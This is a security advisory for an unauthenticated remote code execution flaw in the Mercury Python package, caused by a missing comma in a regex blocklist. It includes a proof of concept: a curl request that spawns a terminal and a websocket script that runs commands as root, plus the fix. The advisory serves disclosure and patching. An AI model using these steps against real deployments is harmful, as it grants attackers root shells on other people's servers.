---
id: "ghsa-f8c7-rwf9-fmgm"
title: "GHSA-f8c7-rwf9-fmgm: Mercury: Unauthenticated Remote Code Execution in /api/terminals - access control bypass"
aliases:
  - "GHSA-f8c7-rwf9-fmgm"
  - "CVE-2026-111057"
order: 79738980
ghsa:
  id: "GHSA-f8c7-rwf9-fmgm"
  severity: "CRITICAL"
  published: "2026-10-19T17:00:54Z"
  modified: "2026-10-19T17:00:54Z"
  ecosystems:
    - "PyPI"
  packages:
    - "mercury"
  cwes:
    - "CWE-185"
    - "CWE-284"
---

# GHSA-f8c7-rwf9-fmgm: Mercury: Unauthenticated Remote Code Execution in /api/terminals - access control bypass

| Field | Value |
| --- | --- |
| Advisory | GHSA-f8c7-rwf9-fmgm |
| Aliases | CVE-2026-111057 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-185](https://cwe.mitre.org/data/definitions/185.html), [CWE-284](https://cwe.mitre.org/data/definitions/284.html) |
| Published | 2026-10-19T17:00:54Z |
| Modified | 2026-10-19T17:00:54Z |
| Reviewed by GitHub | 2026-10-19T17:00:54Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | mercury | introduced 3.0.0, fixed 3.2.4 | \<= 3.2.3 |

## Details

##### Summary
A missing comma in `mercury_app/block_handler.py`'s `BLOCKED_PATTERNS` list causes the blocklist to fail to cover the `/api/terminals` endpoint. As a result, any unauthenticated attacker can spawn a full, interactive OS-level shell on the host running Mercury.

##### Details
The blocklist in `mercury_app/block_handler.py` is defined as:
```
BLOCKED_PATTERNS = [
    # JupyterLab UI + API
    r"/lab(?!/(?:extensions/|api/settings(?:/|$)|api/translations(?:/|$)))(?:/.*)?"
    r"/api/terminals(?:/.*)?",
    r"/api/shutdown(?:/.*)?",
    r"/files(?:/.*)?",
]
```
The missing comma between the first and the second line causes Python to merge the rules, therefore the actual list that is blocked looks like this:

/lab...(?:/.`*`)?/api/terminals(?:/.`*`)? (the first two lines joined together)
/api/shutdown(?:/.`*`)?
/files(?:/.`*`)?

A direct request to `/api/terminals` does not match any of the 3 blocklist rules and is therefore **not blocked**, reaching Jupyter
Server's built-in terminal API, which spawns a real OS shell accessible over a WebSocket connection. No authentication, account, session or pre-existing access to Mercury is required.

##### PoC
Testing was performed on a local Docker deployment (https://runmercury.com/deploy/dockerfile/), Mercury version 3.2.3, default
configuration.
 
**Step 1 - spawn a terminal:**


```
curl -i -X POST http://localhost:8888/api/terminals
```
Response: `{"name": "1", "last_activity": "..."}`

**Step 2 - connect to the terminal and execute commands:**


```
python3 -c "
import websocket, json, time

ws = websocket.create_connection('ws://localhost:8888/terminals/websocket/1')
print(ws.recv())

ws.send(json.dumps(['stdin', 'whoami && id\n']))
time.sleep(1)

ws.settimeout(2)
try:
    while True:
        print(ws.recv())
except Exception:
    pass
"
```


Observed output:

```
["setup", {}]
["stdout", "# "]
["stdout", "whoami && id\r\n"]
["stdout", "root\r\n"]
["stdout", "uid=0(root) gid=0(root) groups=0(root)\r\n# "]
```


Confirms full, interactive root shell access with no authentication or prior access of any kind.


##### Impact
- **Confidentiality:** full read access to any file the Mercury process can access (notebooks, uploaded data, environment variables, secrets).
- **Integrity:** attacker can modify or delete any file, including notebooks served to other users.
- **Availability:** attacker can shut down or crash the server/container.
- **Lateral movement:** the shell can be used as a foothold to attack other systems reachable from the host's network.

Exploitable by any network client that can reach the Mercury server, including the public internet if it is deployed without additional access controls (VPN, reverse-proxy authentication, firewall).

##### Fix
Add the missing comma so `/api/terminals` becomes an independent blocklist rule:
```
BLOCKED_PATTERNS = [
    # JupyterLab UI + API
    r"/lab(?!/(?:extensions/|api/settings(?:/|$)|api/translations(?:/|$)))(?:/.*)?",
    r"/api/terminals(?:/.*)?",
    r"/api/shutdown(?:/.*)?",
    r"/files(?:/.*)?",
]
```

## References

- WEB: <https://github.com/mljar/mercury/security/advisories/GHSA-f8c7-rwf9-fmgm>
- WEB: <https://github.com/mljar/mercury/commit/8c467129037ee9df269d543ac217ffd33b97bf3f>
- PACKAGE: <https://github.com/mljar/mercury>
- WEB: <https://github.com/mljar/mercury/releases/tag/v3.2.4>
